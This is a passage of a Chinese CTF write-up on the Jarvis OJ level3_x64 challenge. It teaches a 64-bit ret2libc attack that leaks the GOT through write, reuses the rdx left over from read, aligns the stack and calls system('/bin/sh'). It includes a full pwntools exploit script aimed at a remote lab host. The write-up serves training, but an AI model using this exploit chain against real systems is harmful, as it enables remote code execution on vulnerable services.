---
title: "Pwn 入门：Jarvis OJ level3_x64——没有 pop rdx，借 read 留下的 0x200 泄露整张 GOT 表"
date: 2026-11-29 15:00:00
updated: 2026-11-29 15:00:00
categories:
  - CTF
  - Pwn
  - 栈溢出
tags:
  - Pwn
  - 栈溢出
  - ret2libc
  - ROP
  - 泄露 libc
  - GOT
  - PLT
  - LibcSearcher
  - 栈对齐
  - 64位
  - pwntools
  - Jarvis OJ
description: 64 位 ret2libc 的第二道坎：write 要三个参数，程序里却只有 pop rdi 和 pop rsi; pop r15，偏偏找不到 pop rdx。别急着继续翻 gadget——vulnerable_function 在调用 read 之前自己把 edx 设成了 0x200，read 返回后这个值还留在 rdx 里。于是第一段直接 write(1, write_got, 0x200)，一次把 write、read、__libc_start_main 三个真实地址全打出来，再用 LibcSearcher 多条件反查版本；第二段补一个 ret 调整栈对齐，pop rdi 喂 /bin/sh，最后跳 system。
difficulty: 入门
topic: Pwn 入门
series: Pwn 入门
series_order: 11
guide:
  - id: recon
    heading: "先把程序看明白"
  - id: stack-offset
    heading: "溢出点与偏移"
  - id: pop-rdi
    heading: "找 gadget：三个参数，只找到两个"
  - id: reuse-rdx
    heading: "没有 pop rdx，就借 read 留下的 rdx"
  - id: ret2plt
    heading: "GOT 表里到底有什么"
  - id: libc-leak
    heading: "决定泄露 write，一次带走三个符号"
  - id: stack-align
    heading: "栈对齐：链子前面为什么要加一个 ret"
  - id: io-sync
    heading: "写 exp：两次输入的时序"
  - id: libc-search
    heading: "算 libc：为什么要多给几个函数地址"
  - id: ret2libc
    heading: "第二段：拿到 system 和 /bin/sh"
permalink: 2026/11/29/pwn-ctf-jarvisoj-level3-x64/
---

{% note primary %}
**一分钟速览**

- **难度**：入门（做完 [Jarvis OJ level2_x64](/2026/11/18/pwn-ctf-jarvisoj-level2-x64/) 之后，正好练“参数寄存器凑不齐”的 ret2libc）
- **考点**：64 位 ROP、ret2libc、GOT 泄露、write 的三参数调用、复用寄存器、栈对齐、LibcSearcher 多条件查库
- **保护**：No RELRO、No Canary、NX enabled、No PIE、not stripped
- **漏洞**：`vulnerable_function` 里 `buf[128]`，却 `read(0, buf, 0x200)`
- **偏移**：`0x80 + 8 = 136` 字节到返回地址
- **关键地址**：`vulnerable_function = 0x4005e6`、`pop rdi; ret = 0x4006b3`、`pop rsi; pop r15; ret = 0x4006b1`、`ret = 0x400499`
- **关键 GOT**：`write@got = 0x600a58`、`read@got = 0x600a60`、`__libc_start_main@got = 0x600a68`
- **利用链**：第一段 `write(1, write_got, 0x200)` 泄露 → 回 `vulnerable_function`；第二段 `ret; pop rdi; /bin/sh; system`
- **难点**：程序里没有 `pop rdx`；借 `read` 之前设好的 `rdx = 0x200`；泄露前必须确认 GOT 已被解析
- **结果**：`system("/bin/sh")` 拿到 shell，`cat /flag`
- **flag**：`CTF2{7d94ad7a-fece-43d1-8c21-15cecd0a2e8f}`
- **思考题**：文中有 10 道，答案默认折叠，建议先自己想一遍
{% endnote %}

{% note info %}
**阅读说明**

- **前置知识**：栈溢出、64 位调用约定（`rdi / rsi / rdx`）、GOT/PLT、ROP、pwntools。如果还没做过 64 位 ret2plt，先看 [Jarvis OJ level2_x64](/2026/11/18/pwn-ctf-jarvisoj-level2-x64/)；ret2libc 的“泄露 → 算基址 → 二段打”如果还比较模糊，可以看 [HGAME 2022 enter the pwn land](/2026/11/23/pwn-ctf-hgame2022-enter-the-pwn-land/#%E5%85%88%E6%89%BE-system%EF%BC%9F%E6%89%BE%E4%BA%86%E4%B8%80%E5%9C%88%EF%BC%8C%E6%B2%A1%E6%9C%89) 里对应的部分。
- **工具**：`file`、`checksec`、IDA、ROPgadget、`readelf`、gdb + pwndbg、pwntools、`LibcSearcher`
- **环境**：Linux（Kali / Ubuntu）。文中的靶场地址是当时的临时环境，现在多半已经失效，请换成自己的靶场或本地环境
- **这里用到的“借寄存器”技巧**：依赖 glibc `read` 的实现细节，不是 ABI 保证。换 libc、换题时要重新确认
- **知识点索引**：每个章节标题下面的 `01 · 程序信息收集 · Lv.1` 小标签，对应页面上方“做题指引”星图里的浮动小球。点小球会跳到对应章节并高亮
- 本文所有操作仅用于**授权靶场和本地环境**，请勿对未授权的目标做任何测试
{% endnote %}

{% note default %}
**做题路线**

`file / checksec` → `IDA 看 main 和 vulnerable_function` → `数偏移 128 + 8` → `找 pop rdi / pop rsi / pop rdx` → `发现没有 pop rdx` → `回头看 read 之前的 mov edx, 0x200` → `第一段 write(1, write_got, 0x200)` → `LibcSearcher 反查 libc` → `第二段 ret; pop rdi; /bin/sh; system` → `拿 shell 读 flag`
{% endnote %}

## 先把程序看明白

<p class="kp-index"><span class="kp-index__no">01</span><span class="kp-index__name">程序信息收集</span><span class="kp-index__lv">Lv.1</span></p>

依旧公式起手：先 `file` + `checksec`，再 IDA 看源码，最后 gdb 跟一遍反汇编。这道题是经典的 ret2libc，但比上一道 [Jarvis OJ level2_x64](/2026/11/18/pwn-ctf-jarvisoj-level2-x64/) 多了一层：程序里既没有现成的 `system@plt`，也找不到 `pop rdx`。

先看 `main`：

![IDA 里的 main](01-main.png)

*图 1：main 先调 `vulnerable_function()`，再 `write(1, "Hello, World!\n", 0xE)`*

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  vulnerable_function();
  return write(1, "Hello, World!\n", 0xEuLL);
}
```

`main` 只做两件事：先调 `vulnerable_function()`，再打印一句 Hello World。所以真正的输入和溢出都在 `vulnerable_function` 里。

先确认保护：

![file 和 checksec](02-checksec.png)

*图 2：64 位 ELF、动态链接、not stripped；No RELRO / No Canary / NX / No PIE*

逐条看：

| 检查项 | 结果 | 对利用的影响 |
| --- | --- | --- |
| 架构 | `amd64` | 参数走寄存器：`rdi`、`rsi`、`rdx` |
| RELRO | No RELRO | GOT 可写，但本题不需要改 GOT |
| Canary | No canary found | 可以直接覆盖返回地址，不用先泄露 Canary |
| NX | enabled | 栈不可执行，不能直接往栈上放 shellcode |
| PIE | No PIE (`0x400000`) | 代码段和 GOT 的地址固定，可以写死 |
| Stripped | No | 函数名还在，IDA 看着舒服 |

再看漏洞函数：

![IDA 里的 vulnerable_function](03-vuln-source.png)

*图 3：`buf[128]`，`read` 却读 `0x200` 字节*

```c
ssize_t vulnerable_function()
{
  _BYTE buf[128]; // [rsp+0h] [rbp-80h] BYREF

  write(1, "Input:\n", 7uLL);
  return read(0, buf, 0x200uLL);
}
```

两个关键信息：

1. `buf` 只有 `128` 字节，`read` 却允许读 `0x200` 字节，**溢出 384 字节**；
2. `read` 之前先 `write(1, "Input:\n", 7)`，说明 `write@plt` 在这之前已经被调用过一次，GOT 里大概率已经填好了真实地址。

`main` 的反汇编也印证了这一点：

![main 的反汇编](04-main-asm.png)

*图 4：`call vulnerable_function` 之后才是 `mov edx, 0xE; mov esi, "Hello..."; mov edi, 1; call write@plt`*

注意 `main` 里的 `write` 是在 `vulnerable_function` 返回之后才执行的。真正先把 `write` 的 GOT 槽填好的，是 `vulnerable_function` 自己那句 `write(1, "Input:\n", 7)`。

`vulnerable_function` 的反汇编：

![vulnerable_function 的反汇编](05-vuln-asm.png)

*图 5：`add rsp, 0xFFFFFFFFFFFFFF80` 就是 `sub rsp, 0x80`；`buf` 在 `rbp-0x80`；`read` 的第三个参数是 `0x200`*

重点先记下来，后面会反复用到：

```asm
0x4005f3 <+13>:  mov    edx, 0x7
0x4005f8 <+18>:  mov    esi, 0x4006d4
0x4005fd <+23>:  mov    edi, 0x1
0x4005fd        call   write@plt          ; write(1, "Input:\n", 7)
0x400602 <+28>:  lea    rax, [rbp-0x80]    ; rax = buf
0x400606 <+32>:  mov    edx, 0x200         ; 第三个参数 = 0x200
0x40060b <+37>:  mov    rsi, rax           ; 第二个参数 = buf
0x40060e <+40>:  mov    edi, 0x0           ; 第一个参数 = 0
0x400613 <+45>:  call   read@plt           ; read(0, buf, 0x200)
0x400618 <+50>:  leave
0x400619 <+51>:  ret
```

最后看一眼函数列表：

![函数列表](06-functions.png)

*图 6：能看到 `write`、`read`、`__libc_start_main`、`vulnerable_function`、`main`，但没有 `system`，也没有后门*

三个结论：

- 程序里**没有** `system` 和现成的 `/bin/sh`，ret2text / ret2plt 直接打的思路走不通；
- 有栈溢出，且 No PIE、No Canary，可以放心写 ROP；
- 程序是动态链接的，`system` 在 libc 里。**只要泄露一个 libc 函数的地址，就能算出整个 libc 的基址。**

这就是 ret2libc。

{% note think **思考 01｜这题为什么不能像 level2_x64 那样，直接 `pop rdi; /bin/sh; system@plt`？** %}
因为 level2_x64 的程序自己导入了 `system`，还有现成的 `/bin/sh` 字符串，`system@plt` 就是一块固定的跳板代码。

这题的程序里没有 `system`，也没有 `/bin/sh`。libc 里有，但 libc 的加载地址受 ASLR 影响，每次运行都可能不同。所以不能写死，必须先泄露一个 libc 函数的真实地址，算出 `libc_base`，再算出 `system` 和 `/bin/sh` 的地址。

一句话：**level2_x64 打的是程序自己的 PLT，level3_x64 打的是 libc 里的符号。**
{% endnote %}

## 溢出点与偏移

<p class="kp-index"><span class="kp-index__no">02</span><span class="kp-index__name">栈溢出偏移</span><span class="kp-index__lv">Lv.2</span></p>

`buf` 在 `rbp-0x80`，`0x80` 就是 128。栈大概长这样：

```text
高地址
+--------------------------+  <- rbp + 0x8
| 返回地址（8 字节）        |  <- 偏移 0x88
+--------------------------+  <- rbp
| 保存的 rbp（8 字节）      |  <- 偏移 0x80
+--------------------------+  <- rbp - 0x80
| buf[128]                 |  <- 偏移 0x00
| ...                      |
+--------------------------+  <- rsp
低地址
```

所以：

```text
buf[128]              : 偏移 0x00 ~ 0x7f   （128 字节）
保存的 rbp            : 偏移 0x80 ~ 0x87   （8 字节）
返回地址              : 偏移 0x88 开始
```

填充长度就是：

```python
PADDING = 128 + 8   # 0x80 + 8 = 0x88 = 136
```

`read` 允许读 `0x200` 字节，第一段链子是 `8` 个 8 字节槽位，总共 `136 + 64 = 200` 字节，完全放得下。

{% note think **思考 02｜为什么偏移是 `128 + 8`，而不是只填 128 字节？** %}
`buf` 结束的位置是保存的 `rbp`，不是返回地址。

- `buf` 占 `0x00 ~ 0x7f`；
- 紧接着 `0x80 ~ 0x87` 是保存的 `rbp`；
- 返回地址从 `0x88` 开始。

只填 128 字节，刚好把 `buf` 写满，返回地址一个字节都没碰到。必须再越过 8 字节的 saved rbp，才能覆盖返回地址。这就是 `128 + 8` 的来历。
{% endnote %}

## 找 gadget：三个参数，只找到两个

<p class="kp-index"><span class="kp-index__no">03</span><span class="kp-index__name">pop rdi 传参</span><span class="kp-index__lv">Lv.3</span></p>

我们要打的是 `write`，它的原型是：

```c
ssize_t write(int fd, const void *buf, size_t count);
```

64 位下三个参数分别走 `rdi`、`rsi`、`rdx`：

| 参数 | 寄存器 | 我们想传的值 |
| --- | --- | --- |
| `fd` | `rdi` | `1`（stdout） |
| `buf` | `rsi` | `write_got`（要泄露的 GOT 槽地址） |
| `count` | `rdx` | 想写多少字节 |

所以要找三个 gadget。先找 `pop rdi`：

![pop rdi](07-pop-rdi.png)

*图 7：`0x4006b3 : pop rdi ; ret`*

再找 `pop rsi`：

![pop rsi](08-pop-rsi.png)

*图 8：`0x4006b1 : pop rsi ; pop r15 ; ret`*

这个 gadget 后面多了一个 `pop r15`。没关系，`r15` 我们不用，但**链子里必须给它留一个 8 字节的位置**，否则它会吃掉下一个 gadget 的地址。

继续找 `pop rdx`：

![找不到 pop rdx](09-pop-rdx.png)

*图 9：`grep 'pop rdx'` 没有任何输出*

试试 `pop edx`：

![找不到 pop edx](10-pop-edx.png)

*图 10：`grep 'pop edx'` 也没有*

那看看能不能用 `mov` 之类的指令间接控制 `rdx`：

![mov gadget](11-mov-gadgets.png)

*图 11：只有 `mov edi, 0x600a88`、`mov byte ptr [rip+...], 1` 这类，没有能把我们控制的值搬进 `rdx` 的 gadget*

到这里，常规思路就卡住了：**三个参数，只凑齐两个。**

{% note think **思考 03｜`pop rsi; pop r15; ret` 里的 `r15` 到底填什么？为什么不能省略？** %}
填什么都行，`0`、`'A' * 8`、`0xdeadbeef` 都可以——`write` 不读 `r15`，它只是被 `pop` 弹进寄存器而已。

但**不能省略**。这个 gadget 的语义是：

```text
pop rsi   ← 栈顶第 1 个 qword
pop r15   ← 栈顶第 2 个 qword
ret       ← 栈顶第 3 个 qword
```

它一次消费三个 8 字节槽位。如果你只给了 `rsi` 的值和下一个 gadget，下一个 gadget 的地址就会被 `pop r15` 吃掉，`ret` 接着跳到后面的参数上，整条链直接错位。

所以链子里必须写成：

```python
p64(pop_rsi_r15_ret) + p64(write_got) + p64(0) + p64(write_plt)
#                        ↑ rsi          ↑ r15      ↑ ret 的目标
```
{% endnote %}

## 没有 pop rdx，就借 read 留下的 rdx

<p class="kp-index"><span class="kp-index__no">04</span><span class="kp-index__name">复用寄存器传参</span><span class="kp-index__lv">Lv.4</span></p>

先别急着找别的 gadget。回头看 `vulnerable_function` 的反汇编，图 5 里有一行很关键：

```asm
0x400606 <+32>:  mov    edx, 0x200
0x40060b <+37>:  mov    rsi, rax
0x40060e <+40>:  mov    edi, 0x0
0x400613 <+45>:  call   read@plt
0x400618 <+50>:  leave
0x400619 <+51>:  ret
```

`read` 的第三个参数就是 `rdx = 0x200`。`read` 返回之后，程序紧接着 `leave; ret`，**中间没有任何指令去改 `rdx`**。

也就是说，等我们劫持到返回地址、开始执行 ROP 链的时候，`rdx` 里还留着 `0x200`。

再检查我们的链子：

```text
ret                  → 只动 rsp
pop rdi; ret         → 只动 rdi
pop rsi; pop r15; ret → 只动 rsi、r15
```

没有一条指令碰 `rdx`。所以 `ret` 到 `write@plt` 的那一刻，三个参数天然就齐了：

```text
rdi = 1          ← pop rdi 设置
rsi = write_got  ← pop rsi 设置
rdx = 0x200      ← read 之前留下的，没人动
```

**这就是这道题的核心：找不到 `pop rdx`，就借程序自己设好的 `rdx`。**

为什么 `read` 之后 `rdx` 还在？拆开看：

1. `read` 的返回值放在 `rax`，不是 `rdx`；
2. glibc 的 `read` 本质上是一个系统调用包装，`syscall` 指令只破坏 `rcx` 和 `r11`，`rdx` 作为入参原样保留；
3. 第一次走 PLT 解析时，`_dl_runtime_resolve` 会保存并恢复包括 `rdx` 在内的参数寄存器，所以即使是第一次调用，`rdx` 也不会丢；
4. 我们的 gadget 都不碰 `rdx`。

{% note warning %}
**这是实现细节，不是 ABI 保证。**

按 SysV 调用约定，`rdx` 是 caller-saved，函数返回后调用者不能假设它还是原值。这题能这么打，是因为 glibc 的 `read` 恰好没改 `rdx`。换 libc 版本、换函数、换题目时，最好在 gdb 里确认一下：

```text
b *0x400619        # read 返回后的 ret
c
p/x $rdx           # 看是不是 0x200
```
{% endnote %}

{% note think **思考 04｜既然 `read` 的返回值在 `rax`，为什么不能把 `rax` 挪到 `rdx` 当长度？** %}
两个原因。

第一，程序里没有 `mov rdx, rax; ret` 这样的 gadget。前面 `grep 'mov '` 翻过，能用的 `mov` 都不是往 `rdx` 写的。

第二，就算有，**`rax` 的值也不一定是 `0x200`**。`read` 返回的是“实际读到了多少字节”。第一段 payload 是 `136` 字节填充加 8 个槽位，一共 `200` 字节，`sendline` 再加一个换行，实际发出去 `201` 字节（`0xc9`）；`read` 读到这些就返回了，`rax` 会是 `0xc9`，不是 `0x200`。（图 14 里的 `Sent 0xa9 bytes` 是第二段 payload 的长度：`136 + 4 × 8 + 1 = 169`。）

而 `rdx` 保存的是**请求长度** `0x200`，不管实际读到多少，它都不变。所以这里用 `rdx` 比用 `rax` 更合适：我们要的是“尽量多写一点”，不是“写实际读到的那么多”。
{% endnote %}

## GOT 表里到底有什么

<p class="kp-index"><span class="kp-index__no">05</span><span class="kp-index__name">ret2plt</span><span class="kp-index__lv">Lv.3</span></p>

要泄露 libc 地址，先得搞清楚 GOT 里存的是什么。

回忆一下 GOT/PLT：

```text
call write@plt
  → jmp [write@got]
     ├─ 第一次：跳到动态解析器，解析出 libc 里的 write，把真实地址写回 GOT
     └─ 之后：GOT 里就是 libc write 的真实地址，直接跳
```

这里有一个非常重要的细节：**在函数第一次被调用之前，GOT 槽里存的不是 libc 地址**，而是指回 PLT 的一段解析桩代码（通常是 `plt + 6`，比如 `write@plt = 0x4004b0`，对应的桩就是 `0x4004b6`）。只有第一次调用完成之后，槽里才会被写成 libc 的真实地址。

看看这个程序导入了哪些函数：

![.dynsym](12-dynsym.png)

*图 12：`.dynsym` 里只有 `write`、`read`、`__libc_start_main`、`__gmon_start__` 这几个导入符号*

再看重定位表：

![.rela.plt](13-relocations.png)

*图 13：`.rela.plt` 里 4 个条目，偏移分别是 `0x600a58`（write）、`0x600a60`（read）、`0x600a68`（`__libc_start_main`）、`0x600a70`（`__gmon_start__`）*

`.got.plt` 的槽位顺序由 `.rela.plt` 的排列决定，链接器按表里的顺序分配。前三个槽位是保留的：

| 地址 | 内容 |
| --- | --- |
| `0x600a40` | GOT[0]：`.dynamic` 的地址 |
| `0x600a48` | GOT[1]：`link_map` |
| `0x600a50` | GOT[2]：解析器入口 |
| `0x600a58` | `write` |
| `0x600a60` | `read` |
| `0x600a68` | `__libc_start_main` |
| `0x600a70` | `__gmon_start__` |

所以 `write` 是第一个用户槽位，后面三个符号是**连续**的。这就是为什么从 `write_got` 开始 dump，一次能把三个地址都带出来。

还有一个坑必须确认：**泄露的函数必须已经被调用过**，否则 GOT 里还是解析桩，不是 libc 地址。

这题的条件刚好满足：

- `write` 在 `vulnerable_function` 里打印 `Input:\n` 时被调用过（图 5 的 `call write@plt`）；
- `read` 在溢出发生前刚刚被调用过（`call read@plt`）；
- `__libc_start_main` 在进程启动时由 `_start` 调用过。

三个槽都填好了，可以放心泄露。

{% note think **思考 05｜为什么参数传 `write_got`，而不是 `write_plt`？** %}
因为 `write` 会把第二个参数当成**内存地址**，去读那个地址上的内容。

- 传 `write_got = 0x600a58`：`write` 读到的是 GOT 槽里存的 libc 地址，打印出来就是我们想要的；
- 传 `write_plt = 0x4004b0`：`write` 读到的是 PLT 跳板代码的机器码，打印出来是一堆 `ff 25 ...`，跟 libc 没关系。

一句话：**GOT 槽的地址是“仓库门牌号”，槽里的值才是“货”。我们传门牌号，让 `write` 自己去取货。**
{% endnote %}

{% note think **思考 06｜如果泄露的函数从来没被调用过，GOT 里会是什么？** %}
是 PLT 的解析桩地址，形如 `0x4004b6`（`write@plt + 6`），不是 `0x7f...` 的 libc 地址。

这时候你拿它去减 libc 偏移，算出来的 `libc_base` 完全是错的；或者 `LibcSearcher` 直接找不到候选。现象通常是：第一段能正常打印，第二段一打就崩。

排查方法很简单：看一眼泄露出来的值。正常的 libc 地址是 `0x7f...` 开头；如果打印出来是 `0x400...`，说明这个槽还没解析，换一个已经调用过的函数，或者先想办法让它调用一次。
{% endnote %}

## 决定泄露 write，一次带走三个符号

<p class="kp-index"><span class="kp-index__no">06</span><span class="kp-index__name">libc 泄露</span><span class="kp-index__lv">Lv.4</span></p>

泄露的目标定成 `write`，理由有两个：

1. `write` 在 `.got.plt` 里排第一，从 `write_got` 开始 dump，后面的 `read`、`__libc_start_main` 自然一起出来；
2. 我们本来就要调用 `write` 来输出，`write@plt` 是现成的。

第一段要构造的调用是：

```c
write(1, write_got, 0x200);
```

它会把从 `write_got` 开始的 `0x200` 字节原样打到 stdout。按前面的槽位表，我们只关心前三段：

| 符号 | GOT 地址 | 相对 `write_got` 的偏移 |
| --- | --- | --- |
| `write` | `0x600a58` | `0x00` |
| `read` | `0x600a60` | `0x08` |
| `__libc_start_main` | `0x600a68` | `0x10` |

从收到的 `0x200` 字节里按偏移切出来就行：

```python
g = lambda name: u64(leak[elf.got[name] - write_got:][:8])
```

这一行做了两次切片：

| 片段 | 作用 |
| --- | --- |
| `elf.got[name] - write_got` | 算出目标符号相对于 `write_got` 的起始偏移 |
| `leak[偏移:]` | 从这个偏移一直切到末尾 |
| `[:8]` | 只取前 8 字节，也就是一个 64 位地址 |
| `u64(...)` | 按小端序解释成整数 |

为什么不只泄露 8 字节？因为 **`rdx` 我们改不了，它固定是 `0x200`**。程序给多少我们收多少，多出来的字节忽略即可。

用 `write` 而不是 `puts` 泄露，还有一个好处：`write` 是二进制安全的，给多少字节就写多少字节，不会在 `\x00` 处停下；`puts` 遇到 `\x00` 就结束，只能打印到第一个零字节。GOT 里全是二进制地址，用 `write` 一次 dump 最省事。

{% note think **思考 07｜为什么不能只泄露 8 字节，非要打 `0x200`？** %}
不是不想，是做不到。`write` 的第三个参数 `count` 在 `rdx` 里，而 `rdx` 是 `read` 之前设好的 `0x200`，我们手里没有 `pop rdx`，改不了它。

能选的只有两个：

- 用 `write`，长度固定 `0x200`，一次 dump 一大片；
- 换别的输出函数，比如 `puts`，长度不受 `rdx` 控制，但 `puts` 遇 `\x00` 停，只能打印到第一个零字节，适合单个地址的低 6 字节。

这题既然 `rdx` 白给了 `0x200`，就顺着它用 `write` 多拿几个符号，反而方便后面查 libc。
{% endnote %}

## 栈对齐：链子前面为什么要加一个 ret

<p class="kp-index"><span class="kp-index__no">07</span><span class="kp-index__name">栈对齐</span><span class="kp-index__lv">Lv.3</span></p>

exp 里两段链子都以 `p64(ret)` 开头。这个 `ret` 不是装饰，是在调栈的奇偶。

SysV 的规则：

- `call` 之前，`rsp % 16 == 0`；
- `call` 会把返回地址压栈，所以**进入函数时 `rsp % 16 == 8`**；
- 函数内部如果用 `movaps` 之类的 SSE 指令，会要求栈地址 16 字节对齐，`rsp` 不对就直接 `SIGSEGV`。

`system` 内部就可能有 `movaps`。所以进 `system` 时，`rsp % 16` 必须是 `8`。

每执行一次 `pop` 或 `ret`，`rsp` 移动 8 字节，`rsp % 16` 就翻转一次。把第一段和第二段的关键节点列出来：

| 进入的位置 | 第一段（有链首 `ret`） | 第二段（有链首 `ret`） |
| --- | --- | --- |
| 链首 `ret` | `0` | `0` |
| `pop rdi; ret` | `8` | `8` |
| `pop rsi; pop r15; ret` | `8` | — |
| `write@plt` | `0` | — |
| `vulnerable_function` | `8` | — |
| `system` | — | `8` ✓ |

拆开看：

- 第一段进入 `write@plt` 时 `rsp % 16 == 0`，严格说是不对齐的。但 `write` 只是一个系统调用包装，不用 `movaps`，所以能跑；
- `write` 返回后跳回 `vulnerable_function`，这时 `rsp % 16 == 8`，正好是函数入口该有的对齐；
- 第二次 `vulnerable_function` 返回后进入第二段，链首 `ret` 再把奇偶翻一次，最后进入 `system` 时是 `8`，正确。

如果第一段不加那个 `ret`，`write` 倒是能以 `8` 进入（对齐正确），但它返回 `vulnerable_function` 时会变成 `0`，第二段的 `system` 就会在 `rsp % 16 == 0` 时进入——轻则崩在 `movaps`，重则控制流直接跑飞。

所以这个 `ret` 的真正作用，是**为第二段的 `system` 调好奇偶**，而不是为了 `write`。

{% note think **思考 08｜为什么 `ret` 要放在链子最前面，而不是放在 `system` 后面？** %}
因为栈是从低地址往高地址“取”的。链首的 `ret` 会先执行，它把 `rsp` 往下移动 8 字节，于是**它后面所有槽位相对于入口的奇偶都翻了一次**。

如果把它放到 `system` 后面，它就不再是“调整对齐的 gadget”，而变成了 `system` 的返回地址——`system` 执行完会 `ret` 到它，然后它再 `ret` 到栈上的下一个值。那不是调对齐，那是给 `system` 安排后事。

规则可以记成：**要调整进入某个函数时的对齐，就把 `ret` 插在那个函数之前；而且只需要一个。**
{% endnote %}

## 写 exp：两次输入的时序

<p class="kp-index"><span class="kp-index__no">08</span><span class="kp-index__name">输入时序同步</span><span class="kp-index__lv">Lv.3</span></p>

万事就绪，开始写脚本：

```python
from LibcSearcher import *
from pwn import *

elf = ELF("./level3_x64")

HOST = '30f55f37d038e34fcb56f1ed.tcp-ctf2.dasctf.com'
PORT = 9999
context(os='linux', arch='amd64', log_level='debug')
context.terminal = ["tmux", "new-window"]

local = 0
if local == 1:
    io = gdb.debug("./level3_x64", gdbscript='''
        b *main
        continue
    ''')
else:
    io = remote(HOST, PORT, ssl=True, sni=HOST)

write_got = elf.got['write']
write_plt = elf.plt['write']
pop_rdi_ret       = 0x4006b3
pop_rsi_r15_ret   = 0x4006b1
ret               = 0x400499
vul_func          = 0x4005e6

PADDING = 128 + 8

# 第一段：write(1, write_got, 0x200)，然后回到 vulnerable_function 再来一次
io.recvuntil(b"Input:\n")
payload  = b'A' * PADDING
payload += p64(ret)                              # 对齐
payload += p64(pop_rdi_ret) + p64(1)             # rdi = 1
payload += p64(pop_rsi_r15_ret) + p64(write_got) + p64(0)  # rsi = write_got, r15 = 填充
payload += p64(write_plt)                        # write(1, write_got, 0x200)
payload += p64(vul_func)                         # 回到 vulnerable_function
io.sendline(payload)

leak = io.recvn(0x200)

g = lambda name: u64(leak[elf.got[name] - write_got:][:8])
write_addr = g("write")
read_addr = g("read")
main_addr = g("__libc_start_main")

libc = LibcSearcher("write", write_addr)
libc.add_condition("read", read_addr)
libc.add_condition("__libc_start_main", main_addr)

libc_base = write_addr - libc.dump('write')
system = libc_base + libc.dump('system')
bin_sh = libc_base + libc.dump('str_bin_sh')

success('libc_base: ' + hex(libc_base))
success('system:    ' + hex(system))
success('bin_sh:    ' + hex(bin_sh))

# 第一段打完后，vulnerable_function 会再打印一次 "Input:\n"，先收掉再发第二段
io.recvuntil(b"Input:\n")

# 第二段：system("/bin/sh")
payload  = b'A' * PADDING
payload += p64(ret)                              # 对齐
payload += p64(pop_rdi_ret) + p64(bin_sh)        # rdi = "/bin/sh"
payload += p64(system)                           # system("/bin/sh")
io.sendline(payload)

io.interactive()
```

几个容易忽略的点：

**第一段结尾回 `vulnerable_function`，不是回 `main`。** `main` 的第一件事也是调用 `vulnerable_function`，直接回 `vul_func` 少走一步，也不用管 `main` 里那句 Hello World 的输出。

**`recvuntil(b"Input:\n")` 要收两次。** 第一次是程序启动时打印的；第二次是第一段 `write` 泄露完、`vulnerable_function` 重新打印的。如果第二次不收，`interactive()` 里会先看到一行残留的 `Input:`。

**用 `recvn(0x200)`，不要用 `recv(0x200)`。** TCP 是流，`recv` 只保证“返回当前能读到的数据”，不保证一次读满 `0x200`。如果只读到 200 字节，后面的切片偏移就全错了。`recvn(n)` 会一直读到 `n` 字节为止。

**`sendline` 末尾的换行不影响溢出。** `read` 不看换行，读到数据就返回；换行只是多出来的一字节，落在返回地址之后，没人管它。

{% note think **思考 09｜`recv(0x200)` 和 `recvn(0x200)` 到底差在哪？** %}
`recv(n)` 是“最多读 n 字节”，它属于**尽力而为**：内核缓冲区里现在有多少就返回多少，可能 512 字节，也可能 200 字节，还可能只有几十字节。

`recvn(n)` 是“必须读满 n 字节”，它会循环调用 `recv`，直到凑够 `n` 字节或者连接断开。

这里 `leak` 后面要按固定偏移切片：

```python
leak[0x00:0x08]   # write
leak[0x08:0x10]   # read
leak[0x10:0x18]   # __libc_start_main
```

只要 `leak` 少一个字节，后面所有偏移都会整体错位，算出来的地址全是垃圾。所以必须用 `recvn`。
{% endnote %}

## 算 libc：为什么要多给几个函数地址

<p class="kp-index"><span class="kp-index__no">09</span><span class="kp-index__name">LibcSearcher</span><span class="kp-index__lv">Lv.3</span></p>

拿到三个真实地址后，交给 `LibcSearcher` 反查版本：

```python
libc = LibcSearcher("write", write_addr)
libc.add_condition("read", read_addr)
libc.add_condition("__libc_start_main", main_addr)

libc_base = write_addr - libc.dump('write')
system = libc_base + libc.dump('system')
bin_sh = libc_base + libc.dump('str_bin_sh')
```

为什么不用一个地址就够了？因为 `LibcSearcher` 匹配的是**地址低位**。ASLR 随机的是页的基址，页内偏移（低 12 位）在同一个 libc 版本里是固定的。只给一个地址，能对上这个低位的 libc 可能有一大堆；给三个地址，三组相对偏移同时对上，候选就少多了。

这题泄露的三个符号都来自同一次运行、同一个 libc，所以它们之间的差值也是固定的：

```text
read_addr  - write_addr  = read_offset  - write_offset
main_addr  - write_addr  = main_offset  - write_offset
```

`add_condition` 干的就是把这两个差值也纳入筛选。

跑起来：

![LibcSearcher 的结果](14-flag.png)

*图 14：LibcSearcher 列出两个 2.23 的候选，选 `0`；随后算出 `libc_base`、`system`、`bin_sh`，第二段 payload 发出去后拿到 shell*

截图里剩下两个候选：

```text
0 - libc6_2.23-0ubuntu11_amd64
1 - libc6_2.23-0ubuntu10_amd64
```

两个都是 64 位的 2.23，偏移非常接近，选哪个一般都能打通；这里选 `0`。

`libc.dump('write')` 返回的是 **`write` 在 libc 里的偏移**，不是地址。所以：

```text
libc_base = write 的真实地址 - write 的偏移
system    = libc_base + system 的偏移
/bin/sh   = libc_base + "/bin/sh" 字符串的偏移
```

`/bin/sh` 在 `LibcSearcher` 里的符号名是 `str_bin_sh`，别写成 `bin_sh` 或者 `binsh`。

如果候选为空，按顺序检查：

1. 泄露出来的是不是 `0x7f...`？如果是 `0x400...`，说明 GOT 还没解析；
2. 用的是不是 32 位 libc？程序是 `amd64`，必须选 64 位库；
3. 三个地址是不是来自同一次运行？跨进程混用地址会破坏相对偏移；
4. `LibcSearcher` 数据库是不是太旧？可以换 libc.rip / libc-database 在线查。

{% note think **思考 10｜如果泄露的是 `read` 而不是 `write`，基址公式要怎么改？** %}
把减数换成 `read` 的偏移就行：

```python
libc_base = read_addr - libc.dump('read')
```

原理不变：**任何一个已知符号的真实地址，减去它在 libc 里的偏移，都是同一个基址。** `write`、`read`、`__libc_start_main` 算出来的 `libc_base` 应该完全一样，可以拿这一点互相验证。

这题选 `write` 只是因为它在 GOT 里排第一，方便一次 dump 三个符号；换成 `read` 也完全能打。
{% endnote %}

## 第二段：拿到 system 和 /bin/sh

<p class="kp-index"><span class="kp-index__no">10</span><span class="kp-index__name">ret2libc</span><span class="kp-index__lv">Lv.4</span></p>

`system` 和 `/bin/sh` 的地址算出来之后，第二段就很简单了：

```python
payload  = b'A' * PADDING
payload += p64(ret)                        # 栈对齐
payload += p64(pop_rdi_ret) + p64(bin_sh)  # rdi = "/bin/sh"
